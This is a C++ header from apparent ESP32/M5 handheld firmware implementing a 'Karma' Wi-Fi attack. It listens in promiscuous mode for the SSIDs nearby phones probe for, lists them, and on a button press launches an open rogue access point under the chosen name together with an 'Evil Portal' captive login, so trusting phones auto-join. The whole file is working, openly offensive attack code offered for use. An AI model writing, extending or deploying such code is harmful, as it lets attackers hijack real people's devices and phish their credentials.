// =============================================================================
//  KarmaApp.h  -  "Karma" probe-response attack.
//     Passively listens for the SSIDs nearby phones are actively probing
//     for (networks they already trust and will auto-join). Pick one and
//     press OK to launch a REAL open AP with that exact name + the Evil
//     Portal captive login straight away - phones that recognise the SSID
//     connect on their own, no fake-beacon guesswork needed.
// =============================================================================
#pragma once
#include "core/App.h"
#include "ui/UI.h"
#include "WifiCommon.h"
#include "EvilPortalApp.h"
extern "C" {
  #include "esp_wifi.h"
}

class KarmaApp : public App {
public:
    KarmaApp() { title = "Karma"; _self = this; }

    void onEnter() override {
        if (!_initDone) { _initDone = true; _n = 0; _sel = 0; }
        WifiCtl::beginRaw(1);
        esp_wifi_set_promiscuous_rx_cb(&cb);
        markDirty();
    }
    void onExit() override {
        esp_wifi_set_promiscuous_rx_cb(nullptr);
        WifiCtl::stop();
    }

    App* tick(Btn b) override {
        switch (b) {
            case Btn::Back: return BACK;
            case Btn::Next: if (_n) { _sel = (_sel + 1) % _n; markDirty(); } return nullptr;
            case Btn::Select:
                if (_n) return new EvilPortalApp(_ssid[_sel]);   // launch the combo
                return nullptr;
            default: return nullptr;
        }
    }

    void draw() override {
        const Palette& p = theme();
        char hdr[28]; snprintf(hdr, sizeof(hdr), "Karma (%d)", _n);
        UI::header(hdr);
        if (_n == 0) {
            M5.Display.fillRect(0, UI::bodyTop(), SCREEN_W, UI::bodyHeight(), p.bg);
            M5.Display.setFont(&fonts::Font0);
            M5.Display.setTextDatum(middle_center);
            M5.Display.setTextColor(p.textDim, p.bg);
            M5.Display.setTextSize(1);
            M5.Display.drawString("listening for probes...",
                                  SCREEN_W/2, UI::bodyTop()+24);
            M5.Display.drawString("walk near some phones",
                                  SCREEN_W/2, UI::bodyTop()+42);
        } else {
            UI::listIco(_n, _sel, [this](int i){ return (const char*)_ssid[i]; },
                        [](int){ return Ico::Skull; });
        }
        UI::footer(_n ? "Scroll" : "-", _n ? "Portal" : "-", "Back");
    }

private:
    static constexpr int MAXS = 32;

    static void cb(void* buf, wifi_promiscuous_pkt_type_t type) {
        if (!_self) return;
        auto* pkt = (wifi_promiscuous_pkt_t*)buf;
        const uint8_t* pl = pkt->payload;
        if (pl[0] != 0x40) return;               // probe request only
        // SSID element starts at offset 24 (tag 0x00, len, ssid...)
        if (pl[24] != 0x00) return;
        int len = pl[25];
        if (len <= 0 || len > 32) return;         // skip wildcard/invalid
        char s[33];
        memcpy(s, pl + 26, len); s[len] = 0;
        for (int i = 0; i < len; ++i)             // printable only
            if (s[i] < 32 || s[i] > 126) return;
        for (int i = 0; i < _self->_n; ++i)
            if (strcmp(_self->_ssid[i], s) == 0) return;
        if (_self->_n < MAXS) strcpy(_self->_ssid[_self->_n++], s);
    }

    inline static KarmaApp* _self = nullptr;
    char _ssid[MAXS][33];
    volatile int _n = 0;
    int  _sel = 0;
    bool _initDone = false;
};
